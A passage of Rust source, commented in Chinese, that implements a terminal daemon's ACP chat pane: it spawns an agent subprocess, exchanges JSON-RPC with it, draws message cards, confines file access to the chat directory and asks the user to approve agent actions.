//! ACP 卡片流（P4 M，规格 2026-12-22；docs/03 第 7 节）：Chat pane 没有终端，daemon 直接起一个 ACP agent
//! 子进程，在它的 stdin / stdout 上跑 JSON-RPC（一行一条）。agent 的更新变成卡片；权限请求变成卡片加一个
//! Feed 请求（收件箱、窗口里的批准）；`fs/*` 只许读写 Chat 的目录里面；`terminal/*` 开成普通的可见 pane。
//!
//! agent 是 daemon 的子进程：daemon 重启后 Chat pane 没有了（记录不存）。
//! 阻塞的调用（initialize、session/new、session/prompt）在各自的线程上等；agent 发来的通知与请求交回 daemon 线程处理。

use berth_i18n::tr;
use std::collections::{HashMap, VecDeque};
use std::io::{BufRead, Read, Write};
use std::path::{Path, PathBuf};
use std::process::{Child, ChildStdin};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex, mpsc};
use std::time::Duration;

use serde_json::{Value, json};
use term_proto::msg::{
    ChatCard, ChatCardKind, ChatReply, ChatRequest, Reason, chat_request::Op, response,
};

use crate::daemon::{Cont, Daemon, ToDaemon};

/// 权限请求挂的 Feed 请求（`Parsed.event`）。
pub(crate) const FEED_EVENT: &str = "berth-acp";
/// agent 用 `elicitation/create` 问用户要东西（C4）：Feed 里是一条提问。
pub(crate) const ELICIT_EVENT: &str = "berth-acp-elicit";

/// 表单里的一个字段：怎么问、答了怎么变回 JSON。
#[derive(Clone, Debug, PartialEq)]
enum Field {
    /// 选一个：(显示的字, 回给 agent 的值)。
    Choice(Vec<(String, Value)>),
    Bool,
    Text,
    Int,
    Num,
}

/// 一个还没答的表单：请求的编号、(字段名, 问题, 字段)、卡片。
struct Elicit {
    id: Value,
    fields: Vec<(String, String, Field)>,
    card: usize,
}
/// 一张卡片最多多长（字符），多的截掉开头。
const CARD_TEXT: usize = 64 * 1024;
/// 一个 Chat 最多留多少张卡片。
const MAX_CARDS: usize = 2000;
/// 读文件最多多大。
const MAX_READ: u64 = 8 << 20;
/// 握手（initialize、session/new）最多等多久；一轮（session/prompt）不设限，取消用 `session/cancel`。
const HANDSHAKE: Duration = Duration::from_secs(60);

fn lock<T>(m: &Mutex<T>) -> std::sync::MutexGuard<'_, T> {
    m.lock().unwrap_or_else(|e| e.into_inner())
}

/// 往 agent 写的、还没写出去的最多积多少（它不读 stdin 了）：超过就结束它。
const MAX_PENDING: usize = 64 << 20;
/// agent 一行（一条消息）最多多长。
const MAX_LINE: usize = 64 << 20;

/// 到 agent 子进程的连接。写 stdin 在自己的线程上（agent 不读了，daemon 线程也不会被卡住）。
pub(crate) struct Conn {
    /// 进程组的编号（Unix 上结束整组用）。
    #[cfg_attr(not(unix), allow(dead_code))]
    pid: u32,
    child: Mutex<Child>,
    out: mpsc::Sender<Vec<u8>>,
    pending: std::sync::atomic::AtomicUsize,
    next: AtomicU64,
    waiting: Mutex<HashMap<u64, mpsc::Sender<Result<Value, String>>>>,
    /// stderr 的最后一点（agent 退出时说给用户听）。
    stderr: Mutex<String>,
}

impl Conn {
    fn new(child: Child, stdin: ChildStdin) -> Arc<Conn> {
        let (tx, rx) = mpsc::channel::<Vec<u8>>();
        let conn = Arc::new(Conn {
            pid: child.id(),
            child: Mutex::new(child),
            out: tx,
            pending: std::sync::atomic::AtomicUsize::new(0),
            next: AtomicU64::new(1),
            waiting: Mutex::new(HashMap::new()),
            stderr: Mutex::new(String::new()),
        });
        let c = Arc::downgrade(&conn);
        std::thread::spawn(move || {
            let mut stdin = stdin;
            for line in rx {
                let n = line.len();
                if stdin.write_all(&line).and_then(|()| stdin.flush()).is_err() {
                    break;
                }
                if let Some(c) = c.upgrade() {
                    c.pending.fetch_sub(n, Ordering::SeqCst);
                }
            }
        });
        conn
    }

    fn send(&self, v: &Value) -> Result<(), String> {
        let mut line = serde_json::to_vec(v).map_err(|e| e.to_string())?;
        line.push(b'\n');
        let n = line.len();
        if self.pending.fetch_add(n, Ordering::SeqCst) + n > MAX_PENDING {
            self.kill();
            return Err(tr!("agent 不读输入了，结束了它").into());
        }
        self.out
            .send(line)
            .map_err(|_| tr!("agent 收不到了").to_string())
    }

    fn call(
        &self,
        method: &str,
        params: Value,
        timeout: Option<Duration>,
    ) -> Result<Value, String> {
        let id = self.next.fetch_add(1, Ordering::SeqCst);
        let (tx, rx) = mpsc::channel();
        lock(&self.waiting).insert(id, tx);
        let sent =
            self.send(&json!({ "jsonrpc": "2.0", "id": id, "method": method, "params": params }));
        if let Err(e) = sent {
            lock(&self.waiting).remove(&id);
            return Err(e);
        }
        let got = match timeout {
            Some(t) => rx
                .recv_timeout(t)
                .map_err(|_| tr!("{method}: agent 没有回应", method = method)),
            None => rx.recv().map_err(|_| tr!("agent 退出了").to_string()),
        };
        lock(&self.waiting).remove(&id);
        got?.map_err(|e| format!("{method}: {e}"))
    }

    fn notify(&self, method: &str, params: Value) {
        let _ = self.send(&json!({ "jsonrpc": "2.0", "method": method, "params": params }));
    }

    fn respond(&self, id: &Value, result: Result<Value, String>) {
        let msg = match result {
            Ok(r) => json!({ "jsonrpc": "2.0", "id": id, "result": r }),
            Err(e) => {
                json!({ "jsonrpc": "2.0", "id": id, "error": { "code": -32000, "message": e } })
            }
        };
        let _ = self.send(&msg);
    }

    /// 结束 agent 和它起的子进程（它在自己的进程组里）。不等它：读线程看到 stdout 关了再回收。
    pub(crate) fn kill(&self) {
        #[cfg(unix)]
        // SAFETY: 只是发信号；进程组是我们起 agent 时建的（pgid = 它的 pid）。
        unsafe {
            libc::kill(-(self.pid as i32), libc::SIGKILL);
        }
        let _ = lock(&self.child).kill();
    }

    /// stdout 关了之后：等它退出（最多 5 秒，不一直拿着锁），拿退出码；还不退就结束它。
    fn reap(&self) -> i32 {
        for _ in 0..100 {
            if let Ok(Some(status)) = lock(&self.child).try_wait() {
                return status.code().unwrap_or(-1);
            }
            std::thread::sleep(Duration::from_millis(50));
        }
        self.kill();
        let _ = lock(&self.child).try_wait();
        -1
    }
}

/// agent 来的权限请求，等用户答。
struct Perm {
    id: Value,
    /// (optionId, kind)
    options: Vec<(String, String)>,
    feed: u64,
    card: usize,
    /// 不是 agent 问的权限，是 Berth 自己拦下来问的（开终端、写文件，C5）：答了再做的那个请求（方法、参数）。
    gate: Option<(String, Value)>,
}

/// agent 要的终端（一个普通 pane）。
struct Term {
    pane: String,
    limit: usize,
    /// 等它退出的 `terminal/wait_for_exit`。
    waiters: Vec<Value>,
}

/// daemon 里一个 Chat 的状态。
pub(crate) struct Chat {
    conn: Arc<Conn>,
    generation: u64,
    session: String,
    /// agent 的命令行（认它是哪家，交接时用）。
    argv: Vec<String>,
    /// agent 说自己支持 `session/load`（会话能在 Chat 与终端之间交接）。
    load_session: bool,
    /// 接着的是这个终端 pane 的会话：接上了把它关掉。
    from: String,
    /// 还没答的表单（Feed 编号 → 表单）。
    elicits: HashMap<u64, Elicit>,
    cwd: PathBuf,
    cards: Vec<ChatCard>,
    seq: u64,
    busy: bool,
    queue: VecDeque<String>,
    tools: HashMap<String, usize>,
    plan: Option<usize>,
    perm: Option<Perm>,
    /// 这次对话里开终端、写文件都允许了（用户选了「这次对话都允许」）。
    trusted: bool,
    /// 下一个开终端 / 写文件的请求刚被允许过一次：不再拦。
    let_through: bool,
    terms: HashMap<String, Term>,
    ended: String,
    /// 做完了几轮。
    turns: u64,
    /// 输入框里的字。
    input: String,
    /// 还没画到终端上的（`chat_flush` 送出去）。
    out: String,
    /// 记录写到了一行的开头。
    fresh_line: bool,
    rows: u16,
    cols: u16,
}

impl Chat {
    fn card(&mut self, kind: ChatCardKind, title: &str, text: &str, status: &str) -> usize {
        self.draw_card(kind, title, text, status);
        self.seq += 1;
        let index = self.cards.len();
        self.cards.push(ChatCard {
            index: index as u64,
            seq: self.seq,
            kind: kind as i32,
            title: title.chars().take(500).collect(),
            text: clip(text),
            status: status.to_string(),
            feed: 0,
        });
        // 太多了：最旧的清空（位置不变，客户端按 index 换）。
        if self.cards.len() > MAX_CARDS {
            let old = self.cards.len() - MAX_CARDS - 1;
            if !self.cards[old].text.is_empty() {
                self.seq += 1;
                self.cards[old].text.clear();
                self.cards[old].seq = self.seq;
            }
        }
        index
    }

    fn touch(&mut self, index: usize, f: impl FnOnce(&mut ChatCard)) {
        if let Some(c) = self.cards.get_mut(index) {
            f(c);
            c.text = clip(&c.text);
            self.seq += 1;
            c.seq = self.seq;
        }
    }

    /// 接着上一张同类的卡片写（一轮里 agent 的话是一块一块来的）；上一张不是同类就开一张新的。
    fn append(&mut self, kind: ChatCardKind, text: &str) {
        let last = self.cards.len().checked_sub(1);
        match last.filter(|i| self.cards[*i].kind == kind as i32) {
            Some(i) => {
                self.put(style_of(kind), text);
                self.touch(i, |c| c.text.push_str(text));
            }
            None => {
                self.card(kind, "", text, "");
            }
        }
    }

    // --- 画到这个 pane 的终端上：上面是记录（滚动区），最下面两行是提示与输入框。 ---

    /// 记录区的最后一行（1 起）。太矮的不分区。
    fn bottom(&self) -> u16 {
        self.rows.saturating_sub(2).max(1)
    }

    /// 写一段记录：回到记录的光标处，写，存回去，再画输入框。agent 给的字去掉控制字符（不让它往终端里注入转义）。
    fn put(&mut self, style: &str, text: &str) {
        let clean: String = text
            .chars()
            .filter(|c| *c == '\n' || *c == '\t' || !c.is_control())
            .collect();
        if clean.is_empty() {
            return;
        }
        self.out.push_str("\x1b8");
        self.out.push_str(style);
        self.out.push_str(&clean.replace('\n', "\r\n"));
        if !style.is_empty() {
            self.out.push_str("\x1b[0m");
        }
        self.out.push_str("\x1b7");
        self.fresh_line = clean.ends_with('\n');
        self.draw_input();
    }

    /// 新的一块：先换到新的一行，空一行。
    fn block(&mut self) {
        let lead = if self.fresh_line { "\n" } else { "\n\n" };
        self.put("", lead);
    }

    fn draw_card(&mut self, kind: ChatCardKind, title: &str, text: &str, status: &str) {
        self.block();
        match kind {
            ChatCardKind::User => self.put("\x1b[1;34m", &format!("› {text}")),
            ChatCardKind::Agent | ChatCardKind::Thought => self.put(style_of(kind), text),
            ChatCardKind::Tool => {
                self.put("\x1b[33m", &format!("⏺ {title}"));
                self.put("\x1b[2m", &format!(" [{status}]"));
                self.put_body(text);
            }
            ChatCardKind::Plan => {
                self.put("\x1b[36m", tr!("计划"));
                self.put_body(text);
            }
            ChatCardKind::Permission => {
                self.put("\x1b[1;31m", &format!("? {title}"));
                self.put_body(text);
                self.put("\x1b[2m", tr!("\n  y 允许 · a 总是允许 · n 拒绝"));
            }
            ChatCardKind::Note => self.put("\x1b[2m", &format!("— {title} {text}")),
            ChatCardKind::Unknown => {}
        }
    }

    /// 卡片的正文：缩进两格，最多 20 行。
    fn put_body(&mut self, text: &str) {
        if text.is_empty() {
            return;
        }
        let lines: Vec<&str> = text.lines().collect();
        let mut body: Vec<String> = lines.iter().take(20).map(|l| format!("  {l}")).collect();
        if lines.len() > 20 {
            body.push(tr!("  …（还有 {v} 行）", v = lines.len() - 20));
        }
        self.put("", &format!("\n{}", body.join("\n")));
    }

    /// 最下面两行：一行提示，一行输入框；光标停在输入框里。
    fn draw_input(&mut self) {
        if self.rows < 4 {
            return;
        }
        let hint = if !self.ended.is_empty() {
            tr!("agent 已经退出了")
        } else if self.perm.is_some() {
            tr!("等你批准：y 允许 · a 总是允许 · n 拒绝")
        } else if self.busy {
            tr!("agent 在做… Ctrl-C 取消这一轮（再说的话排着）")
        } else if self.session.is_empty() {
            tr!("正在连 agent…")
        } else {
            tr!("Enter 发送 · Ctrl-C 取消这一轮")
        };
        // 输入框只放得下最后那一截（按显示宽度算：汉字两格）。
        let room = usize::from(self.cols).saturating_sub(3).max(1);
        let flat = self.input.replace('\n', "⏎");
        let shown = fit_tail(&flat, room);
        let hint = fit_head(hint, usize::from(self.cols).max(1));
        let (hint_row, input_row) = (self.rows - 1, self.rows);
        self.out.push_str(&format!(
            "\x1b[{hint_row};1H\x1b[0m\x1b[2K\x1b[2m{hint}\x1b[0m\x1b[{input_row};1H\x1b[2K› {shown}"
        ));
    }

    /// 尺寸变了（或刚建好）：重设滚动区，记录的光标放到记录区底下。
    fn layout(&mut self, cols: u16, rows: u16, clear: bool) {
        (self.cols, self.rows) = (cols, rows);
        if clear {
            self.out.push_str("\x1b[0m\x1b[H\x1b[2J");
        }
        if rows >= 4 {
            let bottom = self.bottom();
            self.out
                .push_str(&format!("\x1b[1;{bottom}r\x1b[{bottom};1H\x1b7"));
        } else {
            self.out.push_str("\x1b[r\x1b7");
        }
        self.fresh_line = true;
        self.draw_input();
    }
}

fn width(c: char) -> usize {
    usize::from(term_core::width::char_width(c))
}

/// 末尾能放进 `room` 格的那一截。
fn fit_tail(text: &str, room: usize) -> String {
    let mut used = 0;
    let mut out: Vec<char> = Vec::new();
    for c in text.chars().rev() {
        used += width(c);
        if used > room {
            break;
        }
        out.push(c);
    }
    out.into_iter().rev().collect()
}

/// 开头能放进 `room` 格的那一截。
fn fit_head(text: &str, room: usize) -> String {
    let mut used = 0;
    text.chars()
        .take_while(|c| {
            used += width(*c);
            used <= room
        })
        .collect()
}

fn style_of(kind: ChatCardKind) -> &'static str {
    match kind {
        ChatCardKind::Thought => "\x1b[2;3m",
        _ => "",
    }
}

/// JSON-RPC 的 id：整数，也认 `1.0`、`"1"`（有的 agent 这么回）。
fn rpc_id(v: &Value) -> Option<u64> {
    v.as_u64()
        .or_else(|| {
            v.as_f64()
                .filter(|f| f.fract() == 0.0 && *f >= 0.0)
                .map(|f| f as u64)
        })
        .or_else(|| v.as_str().and_then(|s| s.parse().ok()))
}

/// 太长的只留最后 `CARD_TEXT` 个字。
fn clip(text: &str) -> String {
    let n = text.chars().count();
    if n <= CARD_TEXT {
        return text.to_string();
    }
    let tail: String = text.chars().skip(n - CARD_TEXT).collect();
    format!("…{tail}")
}

/// 批准卡片上的字：控制字符与看不见的格式符号（方向、零宽）去掉，连续空白压成一个，
/// 太长时去掉中间、留着头和尾（危险的部分常在尾巴上：路径的最后几段、命令最后跑的那个）。
fn gate_text(s: &str) -> String {
    let invisible = |c: char| {
        c.is_control()
            || matches!(c, '\u{200b}'..='\u{200f}' | '\u{202a}'..='\u{202e}' | '\u{2060}'..='\u{2069}' | '\u{feff}')
    };
    let mut out = String::new();
    let mut space = false;
    for c in s.chars() {
        if c.is_whitespace() || invisible(c) {
            if !space && !invisible(c) {
                out.push(' ');
            }
            space = !invisible(c) || space;
            continue;
        }
        space = false;
        out.push(c);
    }
    let chars: Vec<char> = out.chars().collect();
    if chars.len() <= 360 {
        return out;
    }
    let head: String = chars[..120].iter().collect();
    let tail: String = chars[chars.len() - 220..].iter().collect();
    format!("{head} … {tail}")
}

/// ACP 的内容块（`ContentBlock`）、工具调用的内容（`ToolCallContent`）写成文字。
fn chat_owns(chats: &HashMap<String, Chat>, pane: &str, term: &str) -> bool {
    chats.get(pane).is_some_and(|c| c.terms.contains_key(term))
}

fn content_text(v: &Value) -> String {
    match v["type"].as_str().unwrap_or("") {
        "text" => v["text"].as_str().unwrap_or("").to_string(),
        "content" => content_text(&v["content"]),
        "diff" => tr!("改了 {v}", v = v["path"].as_str().unwrap_or("")),
        "terminal" => tr!("终端 {v}", v = v["terminalId"].as_str().unwrap_or("")),
        "resource_link" | "resource" => v["uri"]
            .as_str()
            .or(v["resource"]["uri"].as_str())
            .unwrap_or("")
            .to_string(),
        "image" => tr!("（图片）").into(),
        _ => String::new(),
    }
}

fn contents_text(v: &Value) -> String {
    match v {
        Value::Array(a) => a
            .iter()
            .map(content_text)
            .filter(|t| !t.is_empty())
            .collect::<Vec<_>>()
            .join("\n"),
        Value::Null => String::new(),
        one => content_text(one),
    }
}

/// `path` 在 `root` 里面（解析了符号链接之后）。还不存在的：往上找到最近一层存在的，看它在不在里面。
fn inside(root: &Path, path: &str) -> Result<PathBuf, String> {
    let p = Path::new(path);
    if !p.is_absolute() {
        return Err(tr!("路径要是绝对的：{path}", path = path));
    }
    if p.components()
        .any(|c| matches!(c, std::path::Component::ParentDir))
    {
        return Err(tr!("路径里不能有 ..：{path}", path = path));
    }
    let mut existing = p;
    let mut rest = Vec::new();
    let real = loop {
        match existing.canonicalize() {
            Ok(r) => break r,
            Err(_) => {
                rest.push(existing.file_name().ok_or(tr!("没有文件名"))?);
                existing = existing.parent().ok_or(tr!("没有上一层"))?;
            }
        }
    };
    let real = rest.iter().rev().fold(real, |p, n| p.join(n));
    match real.starts_with(root) {
        true => Ok(real),
        false => Err(tr!(
            "{path} 不在这个 Chat 的目录（{root}）里",
            path = path,
            root = root.display()
        )),
    }
}

impl Daemon {
    pub(crate) fn on_chat(&mut self, conn: u64, req_id: u64, c: ChatRequest) -> response::Resp {
        let reply = |r: ChatReply| response::Resp::Chat(r);
        match c.op {
            Some(Op::New(n)) => {
                // 接着别的 pane 的会话（会关掉它）：在 pane 里只能动自己工作区的。
                if !n.from_pane.is_empty()
                    && let Err(e) = self.pane_scope(conn, &n.from_pane)
                {
                    return self.reject(req_id, Reason::Invalid, e);
                }
                match self.chat_new(n) {
                    Ok(pane) => reply(ChatReply {
                        pane,
                        ..Default::default()
                    }),
                    Err(e) => self.reject(req_id, Reason::SpawnFailed, e),
                }
            }
            Some(Op::Send(s)) => {
                let pane = match self.chat_pane(&s.pane) {
                    Ok(p) => p,
                    Err(e) => return self.reject(req_id, Reason::NotFound, e),
                };
                if s.text.trim().is_empty() || s.text.len() > crate::daemon::MAX_PROMPT {
                    return self.reject(req_id, Reason::Invalid, tr!("空的或太长（最多 256 KiB）"));
                }
                match self.chat_say(&pane, &s.text) {
                    true => reply(ChatReply {
                        pane,
                        ..Default::default()
                    }),
                    false => self.reject(req_id, Reason::Busy, tr!("agent 已经退出了")),
                }
            }
            Some(Op::Read(r)) => {
                let pane = match self.chat_pane(&r.pane) {
                    Ok(p) => p,
                    Err(e) => return self.reject(req_id, Reason::NotFound, e),
                };
                let chat = &self.chats[&pane];
                // 按序号给，一次最多 8 MiB（帧有上限）：没给完的，下次从给到的那个序号接着要。
                let mut fresh: Vec<&ChatCard> =
                    chat.cards.iter().filter(|c| c.seq > r.after).collect();
                fresh.sort_by_key(|c| c.seq);
                let (mut cards, mut bytes, mut seq) = (Vec::<ChatCard>::new(), 0, chat.seq);
                for c in fresh {
                    bytes += c.text.len() + c.title.len() + 64;
                    if bytes > 8 << 20 && !cards.is_empty() {
                        seq = cards.last().map_or(r.after, |c| c.seq);
                        break;
                    }
                    cards.push(c.clone());
                }
                reply(ChatReply {
                    pane: pane.clone(),
                    cards,
                    seq,
                    busy: chat.busy,
                    ended: chat.ended.clone(),
                    ready: !chat.session.is_empty(),
                    queued: chat.queue.len() as u32,
                    turns: chat.turns,
                })
            }
            Some(Op::Continue(p)) => {
                let pane = match self.chat_pane(&p) {
                    Ok(p) => p,
                    Err(e) => return self.reject(req_id, Reason::NotFound, e),
                };
                if let Err(e) = self.pane_scope(conn, &pane) {
                    return self.reject(req_id, Reason::Invalid, e);
                }
                match self.chat_continue(&pane) {
                    Ok(term) => reply(ChatReply {
                        pane: term,
                        ..Default::default()
                    }),
                    Err(e) => self.reject(req_id, Reason::Invalid, e),
                }
            }
            Some(Op::Cancel(p)) => {
                let pane = match self.chat_pane(&p) {
                    Ok(p) => p,
                    Err(e) => return self.reject(req_id, Reason::NotFound, e),
                };
                self.chat_cancel(&pane);
                reply(ChatReply {
                    pane,
                    ..Default::default()
                })
            }
            None => {
                let _ = conn;
                self.reject(req_id, Reason::Invalid, tr!("空的请求"))
            }
        }
    }

    /// 在终端里接着这个 Chat 的会话：起一个终端 pane（同一个目录、同一个标签），
    /// 等提示符出来打接回会话的那一行（`claude --resume …`），把 Chat 关掉。返回新 pane。
    fn chat_continue(&mut self, pane: &str) -> Result<String, String> {
        let chat = &self.chats[pane];
        if chat.session.is_empty() {
            return Err(tr!("还没连上 agent").into());
        }
        if !chat.load_session {
            return Err(tr!("这个 agent 不支持接着会话（session/load）").into());
        }
        // 这一轮还没做完：交接会把它打断。
        if chat.busy {
            return Err(tr!("agent 正在做这一轮：等它做完，或先停下").into());
        }
        let extra = crate::store::Extra {
            agent: acp_kind(&chat.argv).unwrap_or_default().to_string(),
            session: chat.session.clone(),
            ..Default::default()
        };
        let line = extra
            .resume_line()
            .ok_or_else(|| tr!("不知道这个 agent 的命令行怎么接着会话"))?;
        let np = term_proto::msg::NewPane {
            cwd: chat.cwd.display().to_string(),
            cols: u32::from(chat.cols.max(20)),
            rows: u32::from(chat.rows.max(5)),
            tab: self.state.workspaces.tab_of(pane).unwrap_or_default(),
            ..Default::default()
        };
        let id = self
            .new_pane(0, 0, np)
            .ok_or_else(|| tr!("起不来终端 pane"))?;
        // 新 pane 记着这个会话：它退出了也能恢复。
        self.extras.insert(id.clone(), extra);
        self.type_later(&id, Some(line));
        self.close_pane_now(pane, crate::daemon::DEFAULT_GRACE);
        Ok(id)
    }

    /// 在 pane 里发的请求只能动自己所在工作区的 pane（与标签命令同一个判断）。
    fn pane_scope(&self, conn: u64, pane: &str) -> Result<(), String> {
        let id = self.find(pane).map_err(|(_, m)| m)?;
        let ws = self
            .state
            .workspaces
            .workspace_of_pane(&id)
            .map(|w| w.id.clone())
            .unwrap_or_default();
        self.tab_scope(conn, &ws)
    }

    fn chat_pane(&self, pane: &str) -> Result<String, String> {
        let id = self.find(pane).map_err(|(_, m)| m)?;
        match self.chats.contains_key(&id) {
            true => Ok(id),
            false => Err(tr!("{pane} 不是 Chat pane", pane = pane)),
        }
    }

    /// 起 agent、建 pane；握手在后台做，好了再送排着的话。
    fn chat_new(&mut self, n: term_proto::msg::ChatNew) -> Result<String, String> {
        let argv = match n.argv.is_empty() {
            true => self.config.chat_agent.clone(),
            false => n.argv,
        };
        let Some((prog, args)) = argv.split_first() else {
            return Err(tr!("没有给 agent 的命令（config.toml 的 [chat] agent）").into());
        };
        // 裸的 `berth`（比如内置的 `berth acp-claude`）：用 daemon 旁边的那个，不靠 PATH。
        let cli = (prog == "berth").then(crate::shims::locate_cli).flatten();
        let prog = cli
            .as_ref()
            .map_or(prog.as_str(), |p| p.to_str().unwrap_or(prog));
        // 接着一个终端 pane 里的会话：那个 pane 报过会话，而且是同一家 agent。
        let (from, load) = match n.from_pane.as_str() {
            "" => (String::new(), None),
            p => {
                let id = self.find(p).map_err(|(_, m)| m)?;
                let extra = self.extras.get(&id).cloned().unwrap_or_default();
                if !crate::daemon::valid_session(&extra.session) {
                    return Err(tr!("{p} 里没有能接着的 agent 会话", p = p));
                }
                if acp_kind(&argv) != Some(extra.agent.as_str()) {
                    return Err(tr!("{p} 里的 agent 与这个 Chat 的不是同一家", p = p));
                }
                (id, Some(extra.session))
            }
        };
        let cwd = Path::new(&n.cwd)
            .canonicalize()
            .ok()
            .filter(|p| p.is_dir())
            .ok_or_else(|| tr!("目录不存在：{cwd}", cwd = n.cwd))?;
        let mut cmd = std::process::Command::new(prog);
        cmd.args(args)
            .current_dir(&cwd)
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped());
        // 自己一个进程组：结束时连它起的子进程（npx 包装、工具）一起结束。
        #[cfg(unix)]
        {
            use std::os::unix::process::CommandExt;
            cmd.process_group(0);
        }
        let mut child = cmd
            .spawn()
            .map_err(|e| tr!("起不来 {prog}：{e}", prog = prog, e = e))?;
        let stdin = child.stdin.take().ok_or(tr!("没有 stdin"))?;
        let stdout = child.stdout.take().ok_or(tr!("没有 stdout"))?;
        let stderr = child.stderr.take().ok_or(tr!("没有 stderr"))?;
        let pid = child.id();
        let conn = Conn::new(child, stdin);
        let id = berth_client::ids::new_pane_id();
        let generation = self.generation();
        // stderr：只留最后 2 KB。
        {
            let c = conn.clone();
            std::thread::spawn(move || {
                let mut r = std::io::BufReader::new(stderr);
                let mut line = Vec::new();
                // 一行最多看 4 KB（没有换行的长输出不会撑爆内存）。
                while (&mut r)
                    .take(4096)
                    .read_until(b'\n', &mut line)
                    .is_ok_and(|n| n > 0)
                {
                    let mut s = lock(&c.stderr);
                    s.push_str(&String::from_utf8_lossy(&line));
                    let n = s.chars().count();
                    if n > 2048 {
                        *s = s.chars().skip(n - 2048).collect();
                    }
                    line.clear();
                }
            });
        }
        // stdout：应答交给等着的调用，通知与请求交回 daemon 线程。
        {
            let c = conn.clone();
            let tx = self.tx.clone();
            let pane = id.clone();
            std::thread::spawn(move || {
                let mut r = std::io::BufReader::new(stdout);
                loop {
                    let mut line = Vec::new();
                    match (&mut r)
                        .take(MAX_LINE as u64 + 1)
                        .read_until(b'\n', &mut line)
                    {
                        Ok(0) | Err(_) => break,
                        Ok(_) => {}
                    }
                    // 没有换行、超长的一条：agent 坏了，结束它。
                    if line.len() > MAX_LINE {
                        c.kill();
                        break;
                    }
                    let Ok(v) = serde_json::from_slice::<Value>(&line) else {
                        continue;
                    };
                    let method = v.get("method").and_then(Value::as_str).map(str::to_string);
                    match (method, v.get("id").cloned()) {
                        (None, Some(id)) => {
                            if let Some(tx) = rpc_id(&id).and_then(|i| lock(&c.waiting).remove(&i))
                            {
                                let r = match v.get("error") {
                                    Some(e) => {
                                        Err(e["message"].as_str().unwrap_or("error").to_string())
                                    }
                                    None => Ok(v.get("result").cloned().unwrap_or(Value::Null)),
                                };
                                let _ = tx.send(r);
                            }
                        }
                        (Some(method), id) => {
                            let params = v.get("params").cloned().unwrap_or(Value::Null);
                            let pane = pane.clone();
                            let f: Cont = Box::new(move |d: &mut Daemon| match id {
                                Some(id) => d.acp_request(&pane, generation, id, &method, params),
                                None => d.acp_notice(&pane, generation, &method, params),
                            });
                            if tx.send(ToDaemon::Continue(f)).is_err() {
                                break;
                            }
                        }
                        _ => {}
                    }
                }
                for (_, w) in lock(&c.waiting).drain() {
                    let _ = w.send(Err(tr!("agent 退出了").into()));
                }
                let code = c.reap();
                let f: Cont = Box::new(move |d: &mut Daemon| d.acp_exited(&pane, generation, code));
                let _ = tx.send(ToDaemon::Continue(f));
            });
        }
        let title = match n.title.trim() {
            "" => format!(
                "chat · {}",
                Path::new(prog)
                    .file_name()
                    .map_or(prog.to_string(), |f| f.to_string_lossy().into_owned())
            ),
            t => t.to_string(),
        };
        let mut rec = crate::state::PaneRec::from_durable(crate::state::DurablePane {
            id: id.clone(),
            holder: String::new(),
            argv: argv.clone(),
            cwd: cwd.display().to_string(),
            created_unix_ms: crate::daemon::now_unix_ms(),
            closed_until_ms: 0,
        });
        (rec.cols, rec.rows) = (80, 24);
        rec.title = title;
        rec.alive = true;
        rec.chat = true;
        rec.now_in = cwd.display().to_string();
        // 在 worktree 里开的 Chat 归到那个 worktree（工作区 wt:<id>：它的放手程度管得到这个 Chat）。
        rec.worktree = self.worktree_of_dir(&cwd.display().to_string());
        let rt = crate::daemon::chat_rt(generation, pid);
        self.panes.insert(id.clone(), rt);
        let change = self.state.upsert(rec);
        self.commit(change);
        self.chats.insert(
            id.clone(),
            Chat {
                conn: conn.clone(),
                generation,
                session: String::new(),
                argv: argv.clone(),
                load_session: false,
                from: from.clone(),
                elicits: HashMap::new(),
                cwd: cwd.clone(),
                cards: Vec::new(),
                seq: 0,
                busy: false,
                queue: VecDeque::new(),
                tools: HashMap::new(),
                plan: None,
                perm: None,
                trusted: false,
                let_through: false,
                terms: HashMap::new(),
                ended: String::new(),
                turns: 0,
                input: String::new(),
                out: String::new(),
                fresh_line: true,
                rows: 24,
                cols: 80,
            },
        );
        // 它的「终端」：daemon 画的记录与输入框（窗口、attach 看到的就是它）。
        let scrollback = self.scrollback();
        if let Some(rt) = self.panes.get_mut(&id) {
            let info = berth_pty::client::HolderInfo {
                version: 0,
                root_pid: pid,
                cols: 80,
                rows: 24,
                output_start: 0,
                history_end: 0,
                exited: None,
            };
            rt.term = Some(crate::pane::PaneTerm::new_fresh(&info, scrollback));
        }
        if let Some(chat) = self.chats.get_mut(&id) {
            chat.layout(80, 24, true);
            chat.put("\x1b[2m", &tr!("Chat · {cwd}（ACP）", cwd = cwd.display()));
        }
        self.chat_flush(&id);
        // 握手。
        let tx = self.tx.clone();
        let pane = id.clone();
        std::thread::spawn(move || {
            let caps = json!({
                "protocolVersion": 1,
                "clientCapabilities": {
                    "fs": { "readTextFile": true, "writeTextFile": true },
                    "terminal": true,
                    // 只有表单：不替 agent 打开地址（要凭据的流程它得另想办法）。
                    "elicitation": { "form": {} }
                },
                "clientInfo": { "name": "berth", "version": env!("CARGO_PKG_VERSION") }
            });
            let session = conn
                .call("initialize", caps, Some(HANDSHAKE))
                .and_then(|init| {
                    let can_load = init["agentCapabilities"]["loadSession"].as_bool() == Some(true);
                    let dir = cwd.display().to_string();
                    match load {
                        // 接着终端里的会话：agent 重放历史（session/update），回答没有新的编号。
                        Some(s) if can_load => conn
                            .call(
                                "session/load",
                                json!({ "sessionId": s, "cwd": dir, "mcpServers": [] }),
                                Some(HANDSHAKE),
                            )
                            .map(|_| (s, true)),
                        Some(_) => Err(tr!("这个 agent 不支持接着会话（session/load）").into()),
                        None => conn
                            .call(
                                "session/new",
                                json!({ "cwd": dir, "mcpServers": [] }),
                                Some(HANDSHAKE),
                            )
                            .and_then(|r| {
                                r["sessionId"]
                                    .as_str()
                                    .map(|s| (s.to_string(), can_load))
                                    .ok_or_else(|| tr!("session/new 没有给 sessionId").into())
                            }),
                    }
                });
            let f: Cont = Box::new(move |d: &mut Daemon| d.acp_ready(&pane, generation, session));
            let _ = tx.send(ToDaemon::Continue(f));
        });
        Ok(id)
    }

    /// 把攒着的画面送进这个 pane 的终端（走普通的输出路径：订阅端、未读、活动都照常）。
    pub(crate) fn chat_flush(&mut self, pane: &str) {
        let Some(chat) = self.chats.get_mut(pane) else {
            return;
        };
        if chat.out.is_empty() {
            return;
        }
        let bytes = std::mem::take(&mut chat.out).into_bytes();
        let offset = self.panes.get(pane).map_or(0, |rt| rt.next_offset);
        self.on_output(pane, offset, bytes);
    }
